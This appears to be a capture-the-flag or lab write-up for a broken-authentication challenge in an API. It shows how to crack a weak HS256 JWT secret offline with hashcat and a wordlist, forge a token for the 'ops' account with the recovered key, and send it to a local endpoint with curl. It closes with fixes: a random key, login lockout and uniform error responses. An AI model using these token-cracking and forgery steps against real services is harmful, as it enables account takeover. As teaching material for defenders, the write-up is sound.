# API2: Broken Authentication

**Hint:** Decode your token at any JWT decoder. What algorithm signs it, and how long could the key be?
The flag is shown only to the `ops` account.

## Exploit

The token is an HS256 JWT. Anyone holding one can try keys offline, as fast as their GPU allows:

```bash
echo "$T" > token.txt
hashcat -m 16500 token.txt /usr/share/wordlists/rockyou.txt   # finds the key in seconds
```

With the key, sign your own token for `ops`:

```bash
python3 -c 'import jwt,time; print(jwt.encode({"sub":"ops","exp":int(time.time())+3600}, "ledgerline", algorithm="HS256"))'
curl -s http://127.0.0.1:8000/api/v2/users/me -H "Authorization: Bearer <forged token>"
```

The second weakness: login never counts failures, so passwords can be guessed without limit.

## Why it works

With HMAC-signed tokens, the signing key is the whole of the server's trust. A short dictionary word
falls to an offline attack that the server never sees.

## Fix

`config.py` and `auth.py`:
- A random 256-bit key (`secrets.token_hex(32)`) unless `LEDGERLINE_JWT_SECRET` provides one.
- Five failed logins lock the username for 15 minutes (`429`), and the counter resets on success.
- Unknown usernames and wrong passwords get the same response, so usernames can't be enumerated.
